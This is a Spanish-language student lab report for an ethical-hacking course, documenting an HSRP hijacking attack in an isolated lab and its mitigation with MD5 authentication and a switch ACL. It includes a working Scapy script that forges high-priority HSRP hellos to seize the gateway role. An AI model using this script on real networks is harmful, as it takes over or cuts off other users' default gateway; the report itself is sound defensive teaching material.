#  Laboratorio: HSRP Hijacking y Mitigación

> **Estudiante:** dj &nbsp;|&nbsp; **Matrícula:** 2168
> **Materia:** Hacking Ético 1 — Prof. Diógenes Jiménez
> **Entorno:** GNS3 + VMware Workstation (red aislada, sin salida a internet)
> **Repositorio:** [github.com/sebas533/lab-hsrp-hijacking-2168](https://github.com/sebas533/lab-hsrp-hijacking-2168)

---

## 🎥 Video de Demostración

[![Ver demostración](https://img.shields.io/badge/YouTube-Ver%20video-red?logo=youtube&logoColor=white)](AGREGAR_ENLACE_AQUI)

---

## 📋 Descripción

Este laboratorio demuestra un ataque de **secuestro de HSRP (Hot Standby Router Protocol)**: un atacante (Kali Linux) envía mensajes HSRP falsificados con una prioridad superior a la del router legítimo, logrando asumir el rol de **gateway activo** del grupo de redundancia. Se evidencia el efecto sobre el tráfico de un usuario legítimo, y posteriormente se implementan dos controles de mitigación — **autenticación MD5** en HSRP y una **ACL** en el switch — comprobando que, al repetir el ataque, el router legítimo conserva el rol activo y el usuario no pierde conectividad.

Todo el laboratorio corre **aislado de internet** (red VMware VMnet2, sin DHCP), contra equipos de prueba propios.

---

## 🗺️ Topología

```
                    Kali (Atacante)
                           |
                   Cloud → VMnet2
                           |
                          Gi0/3
                           |
   R1-dj-2168 --Gi0/0-- Switch (SW-dj-2168) --Gi0/2-- PCUSERS
   172.21.68.2              |                      172.21.68.100
   HSRP Active             Gi0/1                   (usuario legítimo)
   Prioridad 110             |
                      R2-dj-2168
                      172.21.68.3
                      HSRP Standby
                      Prioridad 100

   Gateway virtual HSRP (grupo 1): 172.21.68.1
   Red: 172.21.68.0/24  (direccionamiento basado en la matrícula 2168)
```

<p align="center">
  <a href="capturas/09-topologia-r1-r2-sw-pcusers.png"><img src="capturas/09-topologia-r1-r2-sw-pcusers.png" width="420"></a>
  <a href="capturas/31-topologia-final-puertos-switch-e0-e3.png"><img src="capturas/31-topologia-final-puertos-switch-e0-e3.png" width="420"></a>
</p>

### Tabla de direccionamiento

| Equipo | Hostname | Interfaz | IP | Rol |
|---|---|---|---|---|
| R1 | `R1-dj-2168` | Fa0/0 | `172.21.68.2/24` | HSRP Active (prioridad 110) |
| R2 | `R2-dj-2168` | Fa0/0 | `172.21.68.3/24` | HSRP Standby (prioridad 100) |
| Switch | `SW-dj-2168` | VLAN 1 | `172.21.68.4/24` | Switch de acceso |
| PCUSERS | `pcusers-dj-2168` | ens3 | `172.21.68.100/24` | Usuario víctima — gateway `172.21.68.1` |
| Kali | `kali-atacante-dj-2168` | eth0 | `172.21.68.50/24` | Equipo atacante |

---

## 📁 Estructura del Repositorio

```
lab-hsrp-hijacking-2168/
├── README.md
├── capturas/              # 38 evidencias fotográficas, en orden cronológico
├── configs/               # un archivo de configuración por cada equipo de red
│   ├── R1-dj-2168.txt
│   ├── R2-dj-2168.txt
│   ├── SW-dj-2168.txt
│   ├── PCUSERS.txt
│   └── Kali-atacante.txt
├── pcaps/                 # capturas de tráfico (.pcap) del ataque
│   ├── hsrp_ataque.pcap
│   ├── trafico_usuario.pcap
│   └── arp_fallido.pcap
└── scripts/
    └── hsrp_attack.py     # script de ataque HSRP (Scapy)
```

---

## ✅ Objetivos Cumplidos

### 1️⃣ Direccionamiento y conectividad base — **2 pts**

> Direccionamiento IP basado en la matrícula 2168, hostnames con `dj-2168` en todos los equipos de red, y conectividad básica demostrada **antes** de ejecutar el ataque.

Preparación de la red aislada (VMnet2, sin DHCP) y vínculo Cloud de GNS3 ↔ VMware:

<p align="center">
  <a href="capturas/05-editor-red-virtual-vmware.png"><img src="capturas/05-editor-red-virtual-vmware.png" width="300"></a>
  <a href="capturas/06-config-adaptador-vmnet2-kali.png"><img src="capturas/06-config-adaptador-vmnet2-kali.png" width="300"></a>
  <a href="capturas/08-cloud-interfaces-ethernet-vmnet2.png"><img src="capturas/08-cloud-interfaces-ethernet-vmnet2.png" width="300"></a>
</p>

IP asignadas en Kali y PCUSERS:

<p align="center">
  <a href="capturas/12-kali-nmcli-ip-persistente.png"><img src="capturas/12-kali-nmcli-ip-persistente.png" width="420"></a>
  <a href="capturas/15-pcusers-ip-asignada-ping-ok.png"><img src="capturas/15-pcusers-ip-asignada-ping-ok.png" width="420"></a>
</p>

Estado de HSRP **antes del ataque** — R1 Active, R2 Standby:

<p align="center">
  <a href="capturas/17-r1-show-standby-brief-active.png"><img src="capturas/17-r1-show-standby-brief-active.png" width="420"></a>
  <a href="capturas/16-r2-show-standby-brief-standby.png"><img src="capturas/16-r2-show-standby-brief-standby.png" width="420"></a>
</p>

Configuraciones completas en [`configs/`](configs/).

---

### 2️⃣ Ataque — **4 pts**

> El atacante asume el rol de gateway activo del grupo HSRP, con el efecto visible en vivo.

Instalación de Scapy y script de ataque (`scripts/hsrp_attack.py`):

<p align="center">
  <a href="capturas/18-kali-apt-install-scapy.png"><img src="capturas/18-kali-apt-install-scapy.png" width="420"></a>
  <a href="capturas/20-script-hsrp-attack-py.png"><img src="capturas/20-script-hsrp-attack-py.png" width="420"></a>
</p>

```python
IFACE = "eth0"
VICTIM_VIP = "172.21.68.1"
FAKE_PRIORITY = 255   # mayor que 110 (R1) y 100 (R2)

hsrp_pkt = (
    IP(dst="224.0.0.2", src="172.21.68.50") /
    UDP(sport=1985, dport=1985) /
    HSRP(group=1, priority=FAKE_PRIORITY, virtualIP=VICTIM_VIP, state=16)
)
sendp(Ether()/hsrp_pkt, iface=IFACE, loop=1, inter=3)
```

Ataque en ejecución, enviando hellos falsos cada 3 segundos:

<p align="center">
  <a href="capturas/21-ataque-lanzado-primera-vez.png"><img src="capturas/21-ataque-lanzado-primera-vez.png" width="500"></a>
</p>

**Efecto en vivo sobre R1** (log generado automáticamente por IOS):

```
*Dec  9 13:11:14.367: %HSRP-5-STATECHANGE: FastEthernet0/0 Grp 1 state Active -> Speak
*Dec  9 13:11:24.835: %HSRP-5-STATECHANGE: FastEthernet0/0 Grp 1 state Speak -> Standby
```

<p align="center">
  <a href="capturas/22-r1-log-statechange-active-speak-standby.png"><img src="capturas/22-r1-log-statechange-active-speak-standby.png" width="500"></a>
</p>

El atacante (`172.21.68.50`) queda registrado como **Active** del grupo HSRP, desplazando a R1.

---

### 3️⃣ Evidencia y explicación — **4 pts**

> Estado de HSRP, captura de los mensajes falsificados y efecto sobre el tráfico del usuario.

Segunda corrida del ataque — mismo efecto confirmado:

<p align="center">
  <a href="capturas/25-r1-log-segundo-ciclo-statechange.png"><img src="capturas/25-r1-log-segundo-ciclo-statechange.png" width="500"></a>
</p>

Captura de los paquetes HSRP falsificados (`hsrp_ataque.pcap`):

```bash
sudo tcpdump -i eth0 udp port 1985 -c 10 -w hsrp_ataque.pcap
```

<p align="center">
  <a href="capturas/26-kali-hsrp-ataque-pcap-10-paquetes.png"><img src="capturas/26-kali-hsrp-ataque-pcap-10-paquetes.png" width="500"></a>
</p>

Efecto sobre el usuario — IP forwarding activo en Kali, tráfico de PCUSERS bajo escucha:

<p align="center">
  <a href="capturas/23-kali-ataque-tcpdump-ip-forward.png"><img src="capturas/23-kali-ataque-tcpdump-ip-forward.png" width="420"></a>
  <a href="capturas/30-kali-trafico-usuario-3pkts-arp-fallido-5pkts.png"><img src="capturas/30-kali-trafico-usuario-3pkts-arp-fallido-5pkts.png" width="420"></a>
</p>

**Ping desde PCUSERS durante el ataque** (contraste con el "antes" del Objetivo 1):

<p align="center">
  <a href="capturas/28-pcusers-ping-fallido-durante-ataque.png"><img src="capturas/28-pcusers-ping-fallido-durante-ataque.png" width="500"></a>
</p>

> **Explicación:** al asumir el rol de Active sin implementar una pila HSRP real ni responder ARP para la IP virtual `172.21.68.1`, el atacante no logra una intercepción transparente (MITM); en su lugar **interrumpe el servicio de gateway** — el host víctima no resuelve la MAC del gateway y pierde toda salida de tráfico. El efecto observado es una **denegación de servicio (DoS)** derivada del secuestro de HSRP.

---

### 4️⃣ Mitigación — **4 pts**

> Autenticación en HSRP y control de quién puede enviar esos mensajes en el switch, con explicación de cada control.

**a) Autenticación MD5 en HSRP (R1 y R2)**

```
interface FastEthernet0/0
 standby 1 authentication md5 key-string Clave2168Segura
```

🔐 **Qué hace:** cada hello HSRP incluye un hash MD5 calculado con una clave compartida entre los miembros legítimos del grupo. Cualquier hello cuyo hash no coincida es descartado — el paquete falsificado del atacante, al no conocer la clave, queda excluido del grupo aunque anuncie prioridad 255.

<p align="center">
  <a href="capturas/36-r1-show-standby-fa0-0-auth-md5.png"><img src="capturas/36-r1-show-standby-fa0-0-auth-md5.png" width="420"></a>
  <a href="capturas/35-r2-show-standby-fa0-0-auth-md5.png"><img src="capturas/35-r2-show-standby-fa0-0-auth-md5.png" width="420"></a>
</p>

**b) ACL en el switch — limita quién puede enviar HSRP**

```
ip access-list extended BLOQUEA-HSRP
 deny udp any host 224.0.0.2 eq 1985
 permit ip any any
interface GigabitEthernet0/3
 ip access-group BLOQUEA-HSRP in
```

🛡️ **Qué hace:** bloquea, en el puerto de acceso del atacante (Gi0/3 → Cloud/Kali), cualquier paquete UDP dirigido al multicast HSRP (`224.0.0.2:1985`) — el tráfico falsificado nunca llega a los routers. Es defensa en profundidad, complementaria a la autenticación MD5, y **no se aplica en los puertos de R1 o R2** para no interferir con el HSRP legítimo.

<p align="center">
  <a href="capturas/32-switch-acl-bloquea-hsrp-gi0-3.png"><img src="capturas/32-switch-acl-bloquea-hsrp-gi0-3.png" width="500"></a>
</p>

---

### 5️⃣ Comprobación — **4 pts**

> Se repite el ataque y se demuestra que el router legítimo sigue activo y el usuario conserva la salida.

**R1 permanece Active** durante el ataque relanzado (ambas mitigaciones activas):

```
show standby brief
Interface  Grp  Pri  P State   Active  Standby       Virtual IP
Fa0/0      1    110  P Active  local   172.21.68.3   172.21.68.1
```

<p align="center">
  <a href="capturas/37-r1-standby-active-sostenido-durante-ataque.png"><img src="capturas/37-r1-standby-active-sostenido-durante-ataque.png" width="500"></a>
</p>

**PCUSERS conserva la salida:**

```
ping -c 3 172.21.68.1
64 bytes from 172.21.68.1: icmp_seq=1 ttl=255 time=14.7 ms
64 bytes from 172.21.68.1: icmp_seq=2 ttl=255 time=12.3 ms
64 bytes from 172.21.68.1: icmp_seq=3 ttl=255 time=8.54 ms
--- 0% packet loss ---
```

<p align="center">
  <a href="capturas/38-pcusers-ping-exitoso-durante-ataque-mitigado.png"><img src="capturas/38-pcusers-ping-exitoso-durante-ataque-mitigado.png" width="500"></a>
</p>

#### 📊 Antes / Durante (sin mitigar) / Durante (mitigado)

| Momento | Estado de R1 | Ping PCUSERS → 172.21.68.1 |
|---|---|---|
| Antes del ataque | Active | ✅ 0% packet loss, `ttl=255` |
| Durante el ataque — sin mitigación | Standby (atacante Active) | ❌ 100% packet loss |
| Durante el ataque — con mitigación | **Active** (sostenido) | ✅ 0% packet loss, `ttl=255` |

---

### 6️⃣ Repositorio de GitHub — **2 pts**

> `README.md` con enlace de video, propósito, topología, tabla de direccionamiento, explicación del ataque y de la mitigación, con imágenes del antes/ataque/después incrustadas — más un archivo de configuración por equipo y carpetas de imágenes y scripts.

Este documento cumple la estructura pedida: ver [Estructura del Repositorio](#-estructura-del-repositorio) arriba.

---

## 🧩 Resumen de puntuación

| # | Objetivo | Pts |
|---|---|:---:|
| 1 | Direccionamiento y conectividad base | 2 |
| 2 | Ataque | 4 |
| 3 | Evidencia y explicación | 4 |
| 4 | Mitigación | 4 |
| 5 | Comprobación | 4 |
| 6 | Repositorio de GitHub | 2 |
| | **Total** | **20** |

---

## ⚠️ Advertencia ética

Todo el ataque se realizó **exclusivamente dentro de un laboratorio aislado** (VMnet2, sin salida a internet), contra equipos y cuentas de prueba propios, en el marco de la asignación académica de Hacking Ético 1. Esta técnica no debe aplicarse fuera de un entorno controlado y autorizado.

---

<p align="center"><i>Laboratorio HSRP Hijacking — Hacking Ético 1 — Matrícula 2168</i></p>
